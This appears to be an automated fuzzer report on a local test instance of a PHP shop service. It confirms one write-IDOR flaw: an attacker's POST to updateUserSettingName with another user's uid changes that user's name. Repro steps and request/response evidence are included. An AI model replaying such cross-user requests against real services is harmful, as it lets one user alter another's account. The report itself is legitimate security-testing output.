# Fuzzer report — Shuyun123-AppShopService

- Run id: `20261202-233116`
- LLM: **disabled (baseline)**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| write_idor | 1 |
| **total** | 1 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| write_idor | `POST /index.php/Home/Index/updateUserSettingName` | `value` | `fz-victim-idorfuzz` | write_idor |

## Confirmed findings (with evidence)

### write_idor — write-idor-1
- oracle: `write_idor`
- endpoint: `POST /index.php/Home/Index/updateUserSettingName`
- candidate parameter/field: `value` = `fz-victim-idorfuzz`
- detail: attacker (attacker) changed victim's 'userName' 'fzvictim' -> 'fz-victim-idorfuzz' (sent 'fz-victim-idorfuzz', set) at /index.php/Home/Index/updateUserSettingName via body field 'uid'='39'
- repro:
  1. As victim: GET /index.php/Home/Index/login?phone=13800000002&password=Passw0rd123 -> 'userName' = 'fzvictim'
  2. As attacker: POST /index.php/Home/Index/updateUserSettingName with body['uid']='39' (not the attacker's own id) and 'value'='fz-victim-idorfuzz'
  3. As victim: GET /index.php/Home/Index/login?phone=13800000002&password=Passw0rd123 -> 'userName' = 'fz-victim-idorfuzz' = write-IDOR (attacker modified another user's object via a request body field)
- evidence:

  ```json
  owner_baseline: {'status': 200, 'size': 65, 'body': {'uid': '39', 'iconImg': None, 'signName': None, 'userName': 'fzvictim'}}
  attacker_write_request: {'method': 'POST', 'url': 'http://localhost:9088/index.php/Home/Index/updateUserSettingName', 'identity': 'attacker', 'body': {'uid': '39', 'type': 1, 'value': 'fz-victim-idorfuzz'}}
  attacker_write_response: {'status': 200, 'size': 4, 'body': '0200'}
  owner_readback_response: {'status': 200, 'size': 75, 'body': {'uid': '39', 'iconImg': None, 'signName': None, 'userName': 'fz-victim-idorfuzz'}}
  ```
